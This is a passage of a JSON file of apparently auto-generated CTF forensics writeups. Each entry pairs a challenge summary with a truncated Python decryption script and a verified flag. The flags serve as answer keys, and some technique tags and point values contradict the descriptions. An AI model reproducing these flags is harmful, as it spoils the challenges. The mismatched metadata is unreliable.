    "markdown": "# A Photograph of Sarah\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** AES-GCM, Lattice / LLL, RSA, GF(2) / Linear Algebra\n\n## Objective\n> A Photograph for Sarah > Points: 100 > Author: `jasuskixd` > > Among the belongings left behind in an abandoned house, Joel finds a contact sheet with paired photographs. Several of the exposures look distorted, while others have tiny differences that seem deliberate. Someone used the surviving image record to preserve a message that could not safely be written on paper. > > Flag format: `BYPASS_CTF{...}` Provided Resources:\n\n## Triage & Recon\nAnalyzed provided Forensics artifacts.\n\n## Core Approach\n#### Challenge Overview The objective is to recover a hidden flag from a multi-stage forensic/steganographic BMP file. The image contains an embedded trailing payload (`PHOT4`) holding calibration metadata for 8 paired `19×19` grayscale image panels and a 21-page encrypted notebook (`sealed field notes`). Solving the BMP panels produces the initial 40-byte hex token, which decrypts page 1. Each subsequent page `1..20` is a self-contained algorithmic/forensic puzzle whose exact canonical answer decrypts the next page, culminating in page 21 containing the literal flag. #### Tools Used - Shell utilities: `ls`, `file` - Python 3 standard library: `struct`, `json`, `hashlib`, `hmac`, `base64`, `\n\n## Key Steps\n1. Challenge Description: > A Photograph for Sarah > Points: 100 > Author: `jasuskixd` > > Among the belongings left behind in an abandoned house, Joel finds a contact sheet with paired photograph\n2. Solution: #### Challenge Overview The objective is to recover a hidden flag from a multi-stage forensic/steganographic BMP file. The image contains an embedded trailing payload (`P\n3. C. Missing Information: 1. Official Challenge Category: The original challenge prompt did not specify a category label (e.g., Forensics, Steganography, Misc, or Crypto). Confirm the official cat\n\n## Solve Script / Commands\n```python\nimport json, hashlib, hmac, base64, struct, zlib\n\nwith open(\"phot4.json\") as f:\n    NB = json.load(f)[\"notebook\"]\nSALT = bytes.fromhex(NB[\"salt\"])\n\ndef decrypt_and_save(n, prev_answer):\n    page = NB[\"pages\"][n-1]\n    assert page[\"number\"] == n\n    key = hashlib.sha256(prev_answer.encode(\"utf-8\") + SALT).digest()\n    ct = base64.b64decode(page[\"body\"])\n    ks = bytearray()\n    counter = 0\n    while len(ks) < len(ct):\n        ks.extend(hmac.new(key, struct.pack(\">HI\", n, counter), hashlib.sha256).digest())\n        counter += 1\n    pt = zlib.decompress(bytes(a ^ b for a, b in zip(ct, ks)))\n    assert hashlib.sha256(pt).hexdigest() == page[\"sha256\"], f\"SHA mismatch on page {n}\"\n    text = pt.decode(\"utf-8\")\n    with open(f\"page_{n:02d}.txt\", \"w\") as f:\n        f.write(text)\n    print(f\"=== PAGE {n} (len={len(text)}) ===\")\n    try:\n        obj = json.loads(text)\n        print(\"Description:\\n\", obj.get(\"description\", \"\"))\n        for k, v in obj.items():\n            if k in (\"description\", \"evidence\"):\n                continue\n            print(f\"  {k}: {v}\")\n        if \"evidence\" in obj:\n            print(\"Evidence:\")\n            for e in obj[\"evidence\"]:\n                extra = \"\"\n                if \"base64\" in e: extra += f\" b64={len(e['base64'])}\"\n                if \"json\" in e: extra += f\" json_keys={list(e['json'].keys()) if isinstance(e['json'], dict) else type(e['json']).__name__}\"\n                if \"text\" in e: extra += f\" text_len={len(e['text'])}\"\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{4_m3m0ry_7h3_w0rld_c4nn07_3r453}\n```\n\n## Takeaway\n1. Official Challenge Category: The original challenge prompt did not specify a category label (e.g., Forensics, Steganography, Misc, or Crypto). Confirm the official category from the competition scoreboard. 2. Reference PDF Formatting Check: The message referenced `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`, but that PDF was not attached to this conversation, so exact visual layout/styling could not be compared directly against last year's PDF. 4. Full Stage 19 Canonical Answer: Saved intact on disk at `scratch/ans_19.txt` (1,748 bytes); intentionally referenced rather than pasted inline to keep the writeup readable.\n"
  },
  {
    "id": "forensics-ashen-testament",
    "slug": "ashen-testament",
    "title": "Ashen Testament",
    "category": "Forensics",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{ashen_testament_f2bb92ca22d2d6683f745cf3da6b7e86}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "Provided Resources: - Disk image: `Ashen_Testament.img` (stored locally as `media_1798320775348_949af318.img`) - Size: `2,319,360` bytes (`4,530` sectors × `512` bytes, zero remain",
    "objective": "Provided Resources: - Disk image: `Ashen_Testament.img` (stored locally as `media_1798320775348_949af318.img`) - Size: `2,319,360` bytes (`4,530` sectors × `512` bytes, zero remainder) - SHA-256: `230a93418c5a1c12889c1f7135a2688a4831a8ea935a435fc5baded7737be306` - No external URLs were provided.",
    "triage": "Analyzed provided Forensics artifacts.",
    "approach": "#### Challenge Overview `Ashen_Testament.img` is a custom 512-byte-sector forensic disk image containing two sequential layers: 1. Layer 1 (`ASHN2` / `CLK2` / `HIX2` / `PLF2`): A dual-medium, clock-offset, hash-chained record log (with decoy forks and corrupted sectors) that hides a zlib-compressed dispatch token (`DISPATCH-...`). 2. Layer 2 (`PLV4` / `PLX4` / `PLR4`): A 55-stage chained archive where each `PLX4` stream is encrypted by XORing with `SHAKE256(\"AT\"  previous)` and zlib-compressed. Stages 1–54 each contain a `PLR4` bundle of 2 independent technical sub-records (108 sub-records total across 54 stages), covering signal processing, error-correcting codes, finite-field algebra, bina",
    "keySteps": [
      "Challenge Description: Provided Resources: - Disk image: `Ashen_Testament.img` (stored locally as `media_1798320775348_949af318.img`) - Size: `2,319,360` bytes (`4,530` sectors × `512` bytes, z",
      "Solution: #### Challenge Overview `Ashen_Testament.img` is a custom 512-byte-sector forensic disk image containing two sequential layers: 1. Layer 1 (`ASHN2` / `CLK2` / `HIX2` / `P",
      "C. Missing Information: 3. Standalone Per-Stage Scripts: Stages 1–54 were solved via inline `python3` heredocs rather than saved standalone `.py` files (though `driver.py`, `chain_payload.bin`, "
    ],
    "codeSnippet": "#!/usr/bin/env python3\nimport struct, zlib, hashlib, json, sys, os\nfrom collections import defaultdict\n\nIMG_PATH = '/home/gulshan/.gemini/antigravity/brain/fcedb636-6126-46dd-b9f8-f2ced5506d7d/.user_uploaded/media_1798320775348_949af318.img'\nSTATE_PATH = '/home/gulshan/.gemini/antigravity/brain/fcedb636-6126-46dd-b9f8-f2ced5506d7d/scratch/state.json'\n\n_PLX_CACHE = None\n\ndef load_plx():\n    global _PLX_CACHE\n    if _PLX_CACHE is not None:\n        return _PLX_CACHE\n    data = open(IMG_PATH, 'rb').read()\n    n_sec = len(data) // 512\n    plx_by_a = defaultdict(dict)\n    plx_total_c = {}\n    for i in range(n_sec):\n        sec = data[i*512:(i+1)*512]\n        if sec[:4] != b'PLX4':\n            continue\n        a, b, c, length = struct.unpack('>HHHH', sec[4:12])\n        if 12 + length + 4 > 512:\n            continue\n        crc = struct.unpack('>I', sec[12+length:12+length+4])[0]\n        if crc != (zlib.crc32(sec[:12+length]) & 0xffffffff):\n            continue\n        plx_by_a[a][b] = sec[12:12+length]\n        plx_total_c[a] = c\n    _PLX_CACHE = {a: b''.join(plx_by_a[a][b] for b in range(plx_total_c[a])) for a in plx_by_a}\n    return _PLX_CACHE\n\ndef unpack_stage(seq, prev_str):\n    plx = load_plx()\n    ct = plx[seq]\n    ks = hashlib.shake_256(b'AT' + struct.pack('>I', seq) + prev_str.encode('utf-8')).digest(len(ct))\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "3. Standalone Per-Stage Scripts: Stages 1–54 were solved via inline `python3` heredocs rather than saved standalone `.py` files (though `driver.py`, `chain_payload.bin`, and `state.json` containing all 55 verified stage inputs are preserved in the scratch directory).",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Ashen Testament"
      }
    ],
    "markdown": "# Ashen Testament\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Objective\nProvided Resources: - Disk image: `Ashen_Testament.img` (stored locally as `media_1798320775348_949af318.img`) - Size: `2,319,360` bytes (`4,530` sectors × `512` bytes, zero remainder) - SHA-256: `230a93418c5a1c12889c1f7135a2688a4831a8ea935a435fc5baded7737be306` - No external URLs were provided.\n\n## Triage & Recon\nAnalyzed provided Forensics artifacts.\n\n## Core Approach\n#### Challenge Overview `Ashen_Testament.img` is a custom 512-byte-sector forensic disk image containing two sequential layers: 1. Layer 1 (`ASHN2` / `CLK2` / `HIX2` / `PLF2`): A dual-medium, clock-offset, hash-chained record log (with decoy forks and corrupted sectors) that hides a zlib-compressed dispatch token (`DISPATCH-...`). 2. Layer 2 (`PLV4` / `PLX4` / `PLR4`): A 55-stage chained archive where each `PLX4` stream is encrypted by XORing with `SHAKE256(\"AT\"  previous)` and zlib-compressed. Stages 1–54 each contain a `PLR4` bundle of 2 independent technical sub-records (108 sub-records total across 54 stages), covering signal processing, error-correcting codes, finite-field algebra, bina\n\n## Key Steps\n1. Challenge Description: Provided Resources: - Disk image: `Ashen_Testament.img` (stored locally as `media_1798320775348_949af318.img`) - Size: `2,319,360` bytes (`4,530` sectors × `512` bytes, z\n2. Solution: #### Challenge Overview `Ashen_Testament.img` is a custom 512-byte-sector forensic disk image containing two sequential layers: 1. Layer 1 (`ASHN2` / `CLK2` / `HIX2` / `P\n3. C. Missing Information: 3. Standalone Per-Stage Scripts: Stages 1–54 were solved via inline `python3` heredocs rather than saved standalone `.py` files (though `driver.py`, `chain_payload.bin`, \n\n## Solve Script / Commands\n```python\n#!/usr/bin/env python3\nimport struct, zlib, hashlib, json, sys, os\nfrom collections import defaultdict\n\nIMG_PATH = '/home/gulshan/.gemini/antigravity/brain/fcedb636-6126-46dd-b9f8-f2ced5506d7d/.user_uploaded/media_1798320775348_949af318.img'\nSTATE_PATH = '/home/gulshan/.gemini/antigravity/brain/fcedb636-6126-46dd-b9f8-f2ced5506d7d/scratch/state.json'\n\n_PLX_CACHE = None\n\ndef load_plx():\n    global _PLX_CACHE\n    if _PLX_CACHE is not None:\n        return _PLX_CACHE\n    data = open(IMG_PATH, 'rb').read()\n    n_sec = len(data) // 512\n    plx_by_a = defaultdict(dict)\n    plx_total_c = {}\n    for i in range(n_sec):\n        sec = data[i*512:(i+1)*512]\n        if sec[:4] != b'PLX4':\n            continue\n        a, b, c, length = struct.unpack('>HHHH', sec[4:12])\n        if 12 + length + 4 > 512:\n            continue\n        crc = struct.unpack('>I', sec[12+length:12+length+4])[0]\n        if crc != (zlib.crc32(sec[:12+length]) & 0xffffffff):\n            continue\n        plx_by_a[a][b] = sec[12:12+length]\n        plx_total_c[a] = c\n    _PLX_CACHE = {a: b''.join(plx_by_a[a][b] for b in range(plx_total_c[a])) for a in plx_by_a}\n    return _PLX_CACHE\n\ndef unpack_stage(seq, prev_str):\n    plx = load_plx()\n    ct = plx[seq]\n    ks = hashlib.shake_256(b'AT' + struct.pack('>I', seq) + prev_str.encode('utf-8')).digest(len(ct))\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{ashen_testament_f2bb92ca22d2d6683f745cf3da6b7e86}\n```\n\n## Takeaway\n3. Standalone Per-Stage Scripts: Stages 1–54 were solved via inline `python3` heredocs rather than saved standalone `.py` files (though `driver.py`, `chain_payload.bin`, and `state.json` containing all 55 verified stage inputs are preserved in the scratch directory).\n"
  },
  {
    "id": "forensics-boston-ash-archive-forensics-150-pts-author-jesuskixd",
    "slug": "boston-ash-archive-forensics-150-pts-author-jesuskixd",
    "title": "Boston Ash Archive (Forensics, 150 pts, Author: jesuskixd)",
    "category": "Forensics",
    "points": 150,
    "difficulty": "medium",
    "flag": "BYPASS_CTF{c1nd3r5_c4nn07_8ury_7ru7h}",
    "techniques": [
      "RSA",
      "Reed-Solomon / ECC",
      "SQLite Forensics",
      "SQLi / Web"
    ],
    "summary": "Approach-First Nested SQLite & Cryptographic Forensics: GF(256) Reed-Solomon Recovery, XOR-Delta Journal Reconstruction, RBL7 Linking & 20-Stage Chained PLR4 Solving",
    "objective": "Boston Ash Archive models a burned FEDRA administrative wing archive containing damaged sector fragments, competing revisions, and references to missing records inside Boston_Ash_Archive.sqlite (675,840 bytes). An approach-first forensic workflow preserves the original SQLite artifact in read-only mode while peeling back four encapsulation layers: (1) three nested SQLite volumes recovered sequentially via GF(256) Reed-Solomon error correction, XOR-delta journal reconstruction, and 32 linked RBL7 objects; (2) an HMAC-SHA256 + zlib decryption of sealed_evidence into final.sqlite; (3) a SHA-256-linked journal chain yielding the initial dispatch; and (4) 19 chained PLR4 record pairs (38 forensics/reconstruction sub-challenges) keyed by SHAKE256('BI' || seq || previous_answer) + zlib that unlock Sequence 20 and the final flag.",
    "triage": "3.1 Read-Only Triage & Three Nested SQLite Volumes\nForensic hygiene begins by opening Boston_Ash_Archive.sqlite strictly in read-only mode (or working on verified copies) so original timestamps, WAL/journal artifacts, and carved fragments remain untouched. Enumerating all tables, hidden metadata entries, and embedded binary blobs reveals three nested SQLite volumes that must be reconstructed in order:\nVolume 1 (GF(256) Reed-Solomon): Damaged archive sectors are repaired using GF(256) Reed-Solomon decoding, restoring a valid SQLite header and page structure for Volume 2.\nVolume 2 (XOR-Delta Journal): Volume 2 stores fragmented page updates as XOR-delta journal records alongside decoy/competing revisions. Applying the consistent XOR-delta chain reconstructs Volume 3.",
    "approach": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Nested SQLite Volumes, sealed_evidence & 20-Stage PLR4 Chain.\nFigure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "keySteps": [
      "Executive Summary: Boston Ash Archive models a burned FEDRA administrative wing archive containing damaged sector fragments, competing revisions, and references to missing records inside Boston_Ash_A",
      "Step-by-Step Reconstruction Workflow: 3.1 Read-Only Triage & Three Nested SQLite Volumes",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Nested SQLite Volumes, sealed_evidence & 20-Stage PLR4 Chain.",
      "Remediation & Lessons Learned: Read-Only Evidence Handling: Always inspect archives and SQLite databases in read-only mode (or hash-verified working copies) so carved fragments, unallocated pages, and journal de"
    ],
    "codeSnippet": "",
    "takeaway": "Read-Only Evidence Handling: Always inspect archives and SQLite databases in read-only mode (or hash-verified working copies) so carved fragments, unallocated pages, and journal deltas are never overwritten.\nCompeting-Revision Pruning: When burned/damaged archives contain competing revisions, validate every candidate branch against cryptographic chain invariants (SHA-256 parent links, RS syndromes, or downstream zlib/magic headers) before committing.\nRecovery Guardrails: In multi-stage sequential chains (SHAKE256('BI' || seq || prev)), canonical formatting (exact delimiters, newlines, and UTF-8 encoding) is as critical as solving the underlying sub-puzzles.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Reed-Solomon / ECC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Boston Ash Archive (Forensics, 150 pts, Author: jesuskixd)"
      }
    ],
    "markdown": "# Boston Ash Archive (Forensics, 150 pts, Author: jesuskixd)\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** RSA, Reed-Solomon / ECC, SQLite Forensics, SQLi / Web\n\n## Objective\nBoston Ash Archive models a burned FEDRA administrative wing archive containing damaged sector fragments, competing revisions, and references to missing records inside Boston_Ash_Archive.sqlite (675,840 bytes). An approach-first forensic workflow preserves the original SQLite artifact in read-only mode while peeling back four encapsulation layers: (1) three nested SQLite volumes recovered sequentially via GF(256) Reed-Solomon error correction, XOR-delta journal reconstruction, and 32 linked RBL7 objects; (2) an HMAC-SHA256 + zlib decryption of sealed_evidence into final.sqlite; (3) a SHA-256-linked journal chain yielding the initial dispatch; and (4) 19 chained PLR4 record pairs (38 forensics/reconstruction sub-challenges) keyed by SHAKE256('BI' || seq || previous_answer) + zlib that unlock Sequence 20 and the final flag.\n\n## Triage & Recon\n3.1 Read-Only Triage & Three Nested SQLite Volumes\nForensic hygiene begins by opening Boston_Ash_Archive.sqlite strictly in read-only mode (or working on verified copies) so original timestamps, WAL/journal artifacts, and carved fragments remain untouched. Enumerating all tables, hidden metadata entries, and embedded binary blobs reveals three nested SQLite volumes that must be reconstructed in order:\nVolume 1 (GF(256) Reed-Solomon): Damaged archive sectors are repaired using GF(256) Reed-Solomon decoding, restoring a valid SQLite header and page structure for Volume 2.\nVolume 2 (XOR-Delta Journal): Volume 2 stores fragmented page updates as XOR-delta journal records alongside decoy/competing revisions. Applying the consistent XOR-delta chain reconstructs Volume 3.\n\n## Core Approach\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): Nested SQLite Volumes, sealed_evidence & 20-Stage PLR4 Chain.\nFigure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n## Key Steps\n1. Executive Summary: Boston Ash Archive models a burned FEDRA administrative wing archive containing damaged sector fragments, competing revisions, and references to missing records inside Boston_Ash_A\n2. Step-by-Step Reconstruction Workflow: 3.1 Read-Only Triage & Three Nested SQLite Volumes\n3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Nested SQLite Volumes, sealed_evidence & 20-Stage PLR4 Chain.\n4. Remediation & Lessons Learned: Read-Only Evidence Handling: Always inspect archives and SQLite databases in read-only mode (or hash-verified working copies) so carved fragments, unallocated pages, and journal de\n\n## Verified Flag\n```text\nBYPASS_CTF{c1nd3r5_c4nn07_8ury_7ru7h}\n```\n\n## Takeaway\nRead-Only Evidence Handling: Always inspect archives and SQLite databases in read-only mode (or hash-verified working copies) so carved fragments, unallocated pages, and journal deltas are never overwritten.\nCompeting-Revision Pruning: When burned/damaged archives contain competing revisions, validate every candidate branch against cryptographic chain invariants (SHA-256 parent links, RS syndromes, or downstream zlib/magic headers) before committing.\nRecovery Guardrails: In multi-stage sequential chains (SHAKE256('BI' || seq || prev)), canonical formatting (exact delimiters, newlines, and UTF-8 encoding) is as critical as solving the underlying sub-puzzles.\n"
  },
  {
    "id": "forensics-crosstalk-forensics-bypass-ctf-2026-27-200-pts-author-devjr-274-solves",
    "slug": "crosstalk-forensics-bypass-ctf-2026-27-200-pts-author-devjr-274-solves",
    "title": "Crosstalk (Forensics, Bypass CTF 2026–27, 200 pts, Author: devjr, 274 solves)",
    "category": "Forensics",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{dns_txid_br34dcrumb_n0_s1gn4tur3_cr0ss_4rt1f4ct}",
    "techniques": [
      "RANSAC",
      "PCAP / Network",
      "Heap / ROP Pwn"
    ],
    "summary": "Approach-First Network & Crypto Forensics: DNS Transaction ID Covert Channel, Wire-Level Variance Audit & SHA-256 Counter-Mode Keystream Recovery",
    "objective": "Crosstalk pairs two unmodified forensic artifacts: a 2,072-byte network packet capture (capture.pcap) containing 16 outbound DNS queries and a 512-byte encrypted payload blob (dump.bin). Applying an approach-first workflow—starting with a byte-exact wire audit across all 16 frames—exposes a hex-encoded decoy DNS query name (not_the_real_channel.example.com) and isolates only five varying packet offsets. Splitting the 16-bit DNS Transaction IDs (TXID) separates the ASCII instruction \"USE_THE_LOW_IDS!\" in the high bytes from the 16-byte covert key K (3285e642a1affbbb46ffa9749cebe34a) in the low bytes. Because dump.bin embeds the flag inside random padding without any container signature or standard cipher framing, standard block ciphers and KDFs return negative results; applying the challenge's exact SHA-256 counter-mode keystream (SHA-256(K || b\"CTR\" || uint32_be(i)) for i = 0..15) cleanly recovers the flag at plaintext byte offsets 288..347: BYPASS_CTF{dns_txid_br34dcrumb_n0_s1gn4tur3_cr0ss_4rt1f4ct}.",
    "triage": "Both source files were inspected in read-only mode on disk and re-hashed after decryption to guarantee zero mutation:\n3. PCAP Wire Audit & Covert Key Extraction (capture.pcap)\nA full wire audit of capture.pcap confirms 16 identical-length 112-byte UDP/DNS A-query packets (total 24 B global header + 16 × (16 B packet header + 112 B frame) = 2,072 B, 0 trailing bytes). Ethernet MACs (02:00:00:00:00:55 -> 02:00:00:00:00:aa), IPv4 endpoints (10.0.0.5 -> 10.0.0.53), UDP destination port (53), DNS flags (0x0100, QD=1, AN=NS=AR=0), and EDNS/trailing bytes (empty) are 100% invariant across all 16 packets. Every query carries the hex decoy label 6e6f745f7468655f7265616c5f6368616e6e656c.example.com, which decodes to not_the_real_channel.example.com.\nDiffing all 112 frame bytes across the 16 packets isolates exactly five varying byte offsets (alongside linear 1.001 s PCAP timestamp increments):",
    "approach": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): PCAP Wire Audit, TXID Key Extraction, and SHA-256 CTR Decryption.\nFigure 5.2 — User-Provided Verification Screenshot displaying the recovered flag.",
    "keySteps": [
      "Executive Summary: Crosstalk pairs two unmodified forensic artifacts: a 2,072-byte network packet capture (capture.pcap) containing 16 outbound DNS queries and a 512-byte encrypted payload blob (dump",
      "Artifact & Hash Ledger: Both source files were inspected in read-only mode on disk and re-hashed after decryption to guarantee zero mutation:",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): PCAP Wire Audit, TXID Key Extraction, and SHA-256 CTR Decryption.",
      "Lessons Learned & Hardening: DNS TXID Covert-Channel Detection: Diffing every byte across uniform network frames quickly isolates covert protocol-header channels such as DNS Transaction IDs even when query nam"
    ],
    "codeSnippet": "",
    "takeaway": "DNS TXID Covert-Channel Detection: Diffing every byte across uniform network frames quickly isolates covert protocol-header channels such as DNS Transaction IDs even when query names carry explicit decoys.\nVerify Framing Before Cipher Assumptions: Avoid assuming standard block-cipher modes or RFC KDFs without verifying the exact stream/key-derivation specification, especially when custom hash-based counter constructions are in play.\nCross-Artifact & Signatureless Payload Scanning: Uniform ciphertext entropy and random plaintext padding around an ASCII flag defeat naive entropy/magic filters; always scan decrypted outputs with explicit flag-format patterns.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "RANSAC",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "PCAP / Network",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Crosstalk (Forensics, Bypass CTF 2026–27, 200 pts, Author: devjr, 274 solves)"
      }
    ],
    "markdown": "# Crosstalk (Forensics, Bypass CTF 2026–27, 200 pts, Author: devjr, 274 solves)\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** RANSAC, PCAP / Network, Heap / ROP Pwn\n\n## Objective\nCrosstalk pairs two unmodified forensic artifacts: a 2,072-byte network packet capture (capture.pcap) containing 16 outbound DNS queries and a 512-byte encrypted payload blob (dump.bin). Applying an approach-first workflow—starting with a byte-exact wire audit across all 16 frames—exposes a hex-encoded decoy DNS query name (not_the_real_channel.example.com) and isolates only five varying packet offsets. Splitting the 16-bit DNS Transaction IDs (TXID) separates the ASCII instruction \"USE_THE_LOW_IDS!\" in the high bytes from the 16-byte covert key K (3285e642a1affbbb46ffa9749cebe34a) in the low bytes. Because dump.bin embeds the flag inside random padding without any container signature or standard cipher framing, standard block ciphers and KDFs return negative results; applying the challenge's exact SHA-256 counter-mode keystream (SHA-256(K || b\"CTR\" || uint32_be(i)) for i = 0..15) cleanly recovers the flag at plaintext byte offsets 288..347: BYPASS_CTF{dns_txid_br34dcrumb_n0_s1gn4tur3_cr0ss_4rt1f4ct}.\n\n## Triage & Recon\nBoth source files were inspected in read-only mode on disk and re-hashed after decryption to guarantee zero mutation:\n3. PCAP Wire Audit & Covert Key Extraction (capture.pcap)\nA full wire audit of capture.pcap confirms 16 identical-length 112-byte UDP/DNS A-query packets (total 24 B global header + 16 × (16 B packet header + 112 B frame) = 2,072 B, 0 trailing bytes). Ethernet MACs (02:00:00:00:00:55 -> 02:00:00:00:00:aa), IPv4 endpoints (10.0.0.5 -> 10.0.0.53), UDP destination port (53), DNS flags (0x0100, QD=1, AN=NS=AR=0), and EDNS/trailing bytes (empty) are 100% invariant across all 16 packets. Every query carries the hex decoy label 6e6f745f7468655f7265616c5f6368616e6e656c.example.com, which decodes to not_the_real_channel.example.com.\nDiffing all 112 frame bytes across the 16 packets isolates exactly five varying byte offsets (alongside linear 1.001 s PCAP timestamp increments):\n\n## Core Approach\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): PCAP Wire Audit, TXID Key Extraction, and SHA-256 CTR Decryption.\nFigure 5.2 — User-Provided Verification Screenshot displaying the recovered flag.\n\n## Key Steps\n1. Executive Summary: Crosstalk pairs two unmodified forensic artifacts: a 2,072-byte network packet capture (capture.pcap) containing 16 outbound DNS queries and a 512-byte encrypted payload blob (dump\n2. Artifact & Hash Ledger: Both source files were inspected in read-only mode on disk and re-hashed after decryption to guarantee zero mutation:\n3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): PCAP Wire Audit, TXID Key Extraction, and SHA-256 CTR Decryption.\n4. Lessons Learned & Hardening: DNS TXID Covert-Channel Detection: Diffing every byte across uniform network frames quickly isolates covert protocol-header channels such as DNS Transaction IDs even when query nam\n\n## Verified Flag\n```text\nBYPASS_CTF{dns_txid_br34dcrumb_n0_s1gn4tur3_cr0ss_4rt1f4ct}\n```\n\n## Takeaway\nDNS TXID Covert-Channel Detection: Diffing every byte across uniform network frames quickly isolates covert protocol-header channels such as DNS Transaction IDs even when query names carry explicit decoys.\nVerify Framing Before Cipher Assumptions: Avoid assuming standard block-cipher modes or RFC KDFs without verifying the exact stream/key-derivation specification, especially when custom hash-based counter constructions are in play.\nCross-Artifact & Signatureless Payload Scanning: Uniform ciphertext entropy and random plaintext padding around an ASCII flag defeat naive entropy/magic filters; always scan decrypted outputs with explicit flag-format patterns.\n"
  },
  {
    "id": "forensics-fedra-blackout-logs",
    "slug": "fedra-blackout-logs",
    "title": "FEDRA Blackout Logs",
    "category": "Forensics",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7h3_c17y_n3v3r_w0k3}",
    "techniques": [
      "RSA",
      "RANSAC",
      "ELF / Binary RE",
      "Heap / ROP Pwn"
    ],
    "summary": "> When Boston’s quarantine zone lost power, FEDRA personnel abandoned a storage device containing their final operational records. Parts of the device are unreadable, while other s",
    "objective": "> When Boston’s quarantine zone lost power, FEDRA personnel abandoned a storage device containing their final operational records. Parts of the device are unreadable, while other sections contain overlapping copies of the same information. A surviving record of the last completed operation may still exist among the damaged blocks. The challenge is to piece together what the personnel intended to preserve. > > Flag format: `BYPASS_CTF{...}` Provided Resources:",
    "triage": "Analyzed provided Forensics artifacts.",
    "approach": "#### Challenge Overview `FEDRA_Blackout_Logs.img` is a three-layer forensic container: 1. `BLKCAP7` outer disk image: 1,383 CRC32-protected `BSEC` records with bit-permuted/XOR-masked 16-bit sector tags, a 3-level JSON metadata tree (`kind 5` → `kind 4` → `kind 3`), and 205 RAID-5-style XOR-parity extents (`kind 1` data / `kind 2` parity). Reconstructing the extents and zlib-inflating yields a 1,062,912-byte `BLKT2` image. 2. `BLKT2` sector log: 2,076 big-endian 512-byte sectors containing `CLK2` clock-sync records, `HIX2` hash-chained headers, `PLF2` split/XOR-masked payload fragments across two storage media, and 435 `PLX4` transport sectors. Recovering the two clock offsets and walking th",
    "keySteps": [
      "1. FEDRA Blackout Logs: Points: 150 Author: `jasuskixd`",
      "Challenge Description: > When Boston’s quarantine zone lost power, FEDRA personnel abandoned a storage device containing their final operational records. Parts of the device are unreadable, whi",
      "Solution: #### Challenge Overview `FEDRA_Blackout_Logs.img` is a three-layer forensic container: 1. `BLKCAP7` outer disk image: 1,383 CRC32-protected `BSEC` records with bit-permut",
      "C. Missing Information: - Official challenge category: Not included in the original prompt text; categorized here as Forensics / Misc (Algorithmic) based on content."
    ],
    "codeSnippet": "import struct, zlib, hashlib, json\nfrom collections import defaultdict\n\nARCHIVE_PATH = \"/home/gulshan-yadav/.gemini/antigravity/brain/4b939c26-164a-4afe-875f-45e7d89d202d/scratch/archive.bin\"\nDISPATCH = \"DISPATCH-6B135D94C2FF86ABE173F6AAD456048318C448D4A7F0D180\"\n\ndef load_parts():\n    data = open(ARCHIVE_PATH, \"rb\").read()\n    parts = defaultdict(dict)\n    for i in range(len(data)//512):\n        sec = data[i*512:(i+1)*512]\n        if sec[:4] != b\"PLX4\":\n            continue\n        seq, part, total, sz = struct.unpack(\">HHHH\", sec[4:12])\n        payload = sec[12:12+sz]\n        stored_crc, = struct.unpack(\">I\", sec[12+sz:16+sz])\n        if (zlib.crc32(sec[:12+sz]) & 0xffffffff) != stored_crc:\n            continue\n        parts[seq][part] = (total, payload)\n    return parts\n\nPARTS = load_parts()\n\ndef decrypt_seq(seq, prev_str):\n    p = PARTS[seq]\n    total = next(iter(p.values()))[0]\n    blob = b\"\".join(p[k][1] for k in range(total))\n    key = hashlib.shake_256(b\"BA\" + struct.pack(\">I\", seq) + prev_str.encode(\"utf-8\")).digest(len(blob))\n    return zlib.decompress(bytes(a ^ b for a, b in zip(blob, key)))\n\ndef unpack_plr4(raw):\n    if not raw.startswith(b\"PLR4\"):\n        return None\n    pos = 4\n    records = []\n    while pos < len(raw):\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "- Official challenge category: Not included in the original prompt text; categorized here as Forensics / Misc (Algorithmic) based on content.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
